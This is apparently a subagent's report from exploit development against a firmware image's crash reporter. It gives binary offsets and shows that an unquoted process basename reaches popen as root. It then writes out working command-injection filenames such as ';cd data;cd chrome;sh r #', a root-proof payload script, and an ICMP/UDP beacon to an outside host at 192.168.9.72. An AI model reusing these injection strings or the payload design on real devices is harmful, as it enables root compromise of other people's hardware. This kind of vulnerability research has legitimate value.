# Subagent report: root popen basename beacon (Peter, fw 3.78.540761)

## 1. Exact popen command (`work/fw378/squashfs-root/chrome/bin/live_crash_reporter`)
- Single `popen` call: PLT `0x6a890`, call site `0x281d0`; mode `"r"` at `0x8fca`.
- Command = join(argv, `" "`): join fn `0x3ff78`, delimiter `" "` at `0x1761c`, len 1.
- argv = `[dumpstate_path, "-w", "crash-request", "-z", "-o", minidump_path + ".txt.gz"]`
  strings: `"-w"` `0x5e33`, `"crash-request"` `0x6245`, `"-z"` `0x54eb`, `"-o"` `0x944e`, `".txt.gz"` `0x177e8`.
- `dumpstate_path`: `coredump.sh` passes `--bin-dir=/system/chrome` (no `--dumpstate-path`);
  code joins bin-dir + `"dumpstate"` (`0xbcfc`) via path-join `0x30a9c` -> `/system/chrome/dumpstate`.
- `minidump_path` = `/tmp/minidump-<basename30>-pid-<pid>-started-<t>-crashed-<t>.dmp`
  strings: `"minidump-"` `0x16a08`, `"-pid-"` `0x16a12`, `"-started-"` `0x16a18`, `"-crashed-"` `0x16a22`, `".dmp"` `0x91b3`.
- **No quoting anywhere.** Spaces in the basename are preserved and split by the shell.
- Exact command:
  `/system/chrome/dumpstate -w crash-request -z -o /tmp/minidump-<basename30>-pid-<pid>-started-<t>-crashed-<t>.dmp.txt.gz`

## 2. Basename derivation, truncation, sanitization
- `readlink(/proc/<pid>/exe)` at `0x1ae46` -> `0x46984` -> `__readlink_chk` (`0x6a9f0`).
- `basename()` at `0x3075c`: `find_last_of("/")` + `erase(0, pos+1)`. No other sanitization.
- `substr(0,30)` at `0x1aeaa` (`movs r3,#30`) -> `0x1bac0` -> `std::string(src,0,30)`.
- Therefore: basename must be <=30 chars and must **not contain `/`**; spaces/`;`/`#` preserved.
- **CAVEAT:** candidate `;sh /data/chrome/r #` is 20 chars, but as a filename in
  `/data/chrome` its basename is `r #` (last `/` before `r`). Verified with device `basename`.
  Use slash-free basename: `;cd data;cd chrome;sh r #` (25 chars).
- Resulting command:
  `/system/chrome/dumpstate -w crash-request -z -o /tmp/minidump-;cd data;cd chrome;sh r #-pid-<pid>-started-<t>-crashed-<t>.dmp.txt.gz`

## 3. Shell / comment behavior
- `/bin/sh` -> `ash` (90,992 B); tested device `ash` under `qemu-arm-static`.
- `echo A;echo B #-pid-...` prints `A` and `B`: `#` after a space starts a comment.
- `echo B#-pid` prints `B#-pid`: no space => not a comment. Keep the space before `#`.
- `ash` with empty env sets default `PATH=/usr/bin:/bin` (verified `env -i`), so `/bin` tools resolve.
- `coredump.sh` runs from kernel `core_pattern` with no PATH (usermodehelper `envp=NULL`) and
  exports only `LD_LIBRARY_PATH`; it does not export PATH. Rely on ash default PATH.

## 4. Device tools / beacon
- `/bin` (== `/system/bin`): `ash`/`sh`, `cp`, `id`, `ping`, `ping6`, `toybox`, `toolbox`, `netstat`, `ifconfig`,
  `route`, `dnsmasq`, `dhcpcd`, `sntpd`, `wpa_supplicant`, etc. **No busybox, no wget, no curl, no nc.**
- `toybox` applets: no wget/nc/curl/telnet; has `traceroute`/`traceroute6`/`netstat`/`ifconfig`/`route`.
- `/usr/bin` is empty; `/xbin` only `procrank`.
- Shortest reliable network beacon: ICMP ping to mido:
  `ping -c 1 -W 1 192.168.9.72`
  (mido: `tcpdump -ni any icmp`; optional `-p 484f4d45` pattern).
- UDP fallback (no raw ICMP): `toybox traceroute -4 -U -m 1 -p 9999 -q 1 192.168.9.72`.
- TCP/HTTP beacon needs a static ARM ELF downloaded to `/data/chrome` (no wget/curl/nc).
- Proposed `/data/chrome/r` script (run via `sh r`):
  ```
  id > /data/root_id
  ping -c 1 -W 1 192.168.9.72
  ```
  `/data` is 0755 root:root, so `/data/root_id` is root-only write proof.

## 5. `/data/random_seed` and `/data/chrome/r` creation
- `/data/random_seed`: created by `initramfs/sbin/update_bootid_and_urandom.sh` (`init.rc:341`);
  512 B from `/dev/urandom`, `chmod 600` root, used to seed `/dev/urandom` at boot. Root-only read.
- `/data/chrome` is 0770 chrome:chrome (`init.rc:146`); download manager has already written a
  516 B payload to `/data/chrome/;cd data;cp random_seed x`. Plain `r` is safe to download.
- Caveats: Chrome stages downloads in `/tmp/.org.chromium.Chromium.*`; `/tmp` must have free
  space or downloads cancel. Ensure `/data/chrome/r` is absent (else `r (1)`); verify via `file://`.
- cwd of `coredump.sh`/`live_crash_reporter` is `/` (kernel usermodehelper; existing proof uses
  `cd data`). `dumpstate` runs first with `-o /tmp/minidump-` (harmless) before our commands.
